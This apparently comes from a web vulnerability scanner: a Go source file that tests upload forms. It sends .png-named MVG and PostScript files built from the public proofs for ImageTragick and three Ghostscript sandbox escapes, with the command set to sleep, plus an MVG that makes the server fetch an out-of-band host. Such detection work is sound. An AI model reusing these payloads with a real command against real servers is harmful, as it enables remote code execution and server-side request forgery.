package web

import (
	"context"
	"fmt"
	"strconv"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/pkg/finding"
)

const ruleUploadImageCommand = "http.upload.image-command"

// imageCommands are images whose processing runs sleep {secs}, each the
// public proof of its CVE with the command changed: an MVG whose fill URL
// closes the quote of ImageMagick's delegate command (ImageTragick), and
// PostScript documents that leave Ghostscript's -dSAFER sandbox and open a
// %pipe% device. Image processors (ImageMagick, GraphicsMagick, Pillow)
// read an upload by its content (MVG, %!PS), whatever its name.
var imageCommands = []struct{ cve, fixed, doc string }{
	// The https delegate's command line, built with the URL in double
	// quotes (ImageMagick before 6.9.3-10 and 7.0.1-1).
	{"CVE-2016-3714", "ImageMagick 6.9.3-10 or 7.0.1-1 (with a policy disabling the URL coders)",
		"push graphic-context\nviewbox 0 0 640 480\nfill 'url(https://127.0.0.1/yawast.jpg\"|sleep {secs}\")'\npop graphic-context\n"},
	// Restoring a saved state after an error leaves SAFER off (9.23).
	{"CVE-2018-16509", "Ghostscript 9.24", "%!PS\nuserdict /setpagedevice undef\nsave\nlegal\n{ null restore } stopped { pop } if\n" +
		"{ legal } stopped { pop } if\nrestore\nmark /OutputFile (%pipe%sleep {secs}) currentdevice putdeviceprops\n"},
	// A restore that fails part way leaves LockSafetyParams off (to 9.25).
	{"CVE-2018-19475", "Ghostscript 9.26", "%!PS\n0 1 300367 {} for\n{save restore} stopped {} if\n(%pipe%sleep {secs}) (w) file\n"},
	// .forceput reached through .actual_pdfpaintproc's arrays (to 9.26).
	{"CVE-2019-6116", "Ghostscript 9.27", "%!PS\n" +
		"/.actual_pdfpaintproc pdfdict /.actual_pdfpaintproc get def\n" +
		"/exploit {\n" +
		"    /forceput exch def\n" +
		"    systemdict /SAFER false forceput\n" +
		"    userparams /LockFilePermissions false forceput\n" +
		"    systemdict /userparams get /PermitFileControl [(*)] forceput\n" +
		"    systemdict /userparams get /PermitFileWriting [(*)] forceput\n" +
		"    systemdict /userparams get /PermitFileReading [(*)] forceput\n" +
		"    save restore\n" +
		"    stop\n" +
		"} def\n" +
		"errordict /typecheck {\n" +
		"    /typecount typecount 1 add def\n" +
		"    typecount ==\n" +
		"    typecount 1 eq { null } if\n" +
		"    typecount 2 eq { pop 7 get exploit } if\n" +
		"    typecount 3 eq { (unexpected)= quit }  if\n" +
		"} put\n" +
		"<<\n" +
		"    /typecount      0\n" +
		"    /PDFfile        { currentfile }\n" +
		"    /q              { }\n" +
		"    /oget           { pop pop 0 }\n" +
		"    /pdfemptycount  { }\n" +
		"    /gput           { }\n" +
		"    /resolvestream  { }\n" +
		"    /pdfopdict      { }\n" +
		"    /.pdfruncontext { 0 1 mark }\n" +
		"    /pdfdict        { \n" +
		"        true\n" +
		"    }\n" +
		">> begin <<>> <<>> { .actual_pdfpaintproc } stopped pop\n" +
		"(%pipe%sleep {secs}) (w) file closefile\n" +
		"quit\n"},
}

// imageCommandLast emits imageCommand's findings.
func (u *uploader) imageCommandLast(ctx context.Context, stem string) {
	for _, f := range u.imageCommand(ctx, stem) {
		u.env.Emit(f)
	}
	u.imageFetch(ctx, stem)
}

// imageCommand uploads each image, named .png, with sleep(n): the upload's
// answer delayed as asked (inject.ConfirmDelay: a 0 control, the delay
// doubled) means the site's image processor ran the command. Only a site that processes
// uploads before it answers shows the delay. Each image is uploaded under
// one name throughout its confirmation, so it counts once against the
// endpoint's creation budget; each that runs is a finding, keyed by its
// CVE.
func (u *uploader) imageCommand(ctx context.Context, stem string) []finding.Finding {
	var out []finding.Finding
	for i, g := range imageCommands {
		if ctx.Err() != nil {
			return out
		}
		name := stem + "-cmd" + strconv.Itoa(i) + ".png"
		var last *httpx.Exchange
		doc := func(secs int) string { return strings.ReplaceAll(g.doc, "{secs}", strconv.Itoa(secs)) }
		res, ok, err := inject.ConfirmDelay(ctx, u.env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
			ex, _, _ := u.send(ctx, upload{name: name, ctype: "image/png", content: []byte(doc(secs))})
			if ex == nil {
				return 0, fmt.Errorf("upload failed")
			}
			if secs > 0 && last == nil {
				last = ex
			}
			return ex.Duration, nil
		})
		if err != nil || !ok || last == nil {
			continue
		}
		ev := last.Evidence()
		ev.Payload = name + ": " + doc(res.Seconds)
		ev.Data = map[string]string{"cve": g.cve, "fixed_in": g.fixed, "timings": fmt.Sprint(res.Observed),
			"form": u.form.page.String(),
			"how": fmt.Sprintf("an upload named .png whose processing runs sleep(n) (%s's proof) delayed the answer as asked "+
				"(%v, with controls and the delay doubled): the site's image processor ran the command", g.cve, res.Observed)}
		out = append(out, finding.Finding{RuleID: ruleUploadImageCommand, Confidence: finding.ConfidenceFirm, Location: u.location(),
			Key: g.cve, Evidence: ev})
	}
	return out
}

const ruleUploadImageFetch = "http.upload.image-fetch"

// imageFetch, with --oob, uploads an MVG whose fill URL names the
// out-of-band host: ImageMagick before 6.9.3-10 and 7.0.1-1 fetches what an
// image's url: names (CVE-2016-3718), so anyone who can upload an image
// makes the server request what it can reach. The lookup is the finding.
func (u *uploader) imageFetch(ctx context.Context, stem string) {
	if u.env.Settings.OOB == nil {
		return
	}
	var payload string
	sent := &inject.OOBProbe{}
	host, ok := u.env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		ev := inject.OOBEvidence(sent, payload, is, map[string]string{"cve": "CVE-2016-3718", "form": u.form.page.String(),
			"shown": "an uploaded MVG whose fill URL named the out-of-band host made the server look it up: the site's image " +
				"processor fetches what an image names"})
		return finding.Finding{RuleID: ruleUploadImageFetch, Confidence: inject.OOBConfidence(is), Location: u.location(), Evidence: ev}, true
	})
	if !ok {
		return
	}
	payload = "push graphic-context\nviewbox 0 0 640 480\nfill 'url(http://" + host + "/yawast.jpg)'\npop graphic-context\n"
	if ex, _, _ := u.send(ctx, upload{name: stem + "-fetch.png", ctype: "image/png", content: []byte(payload)}); ex != nil {
		sent.Sent(ex)
	}
}
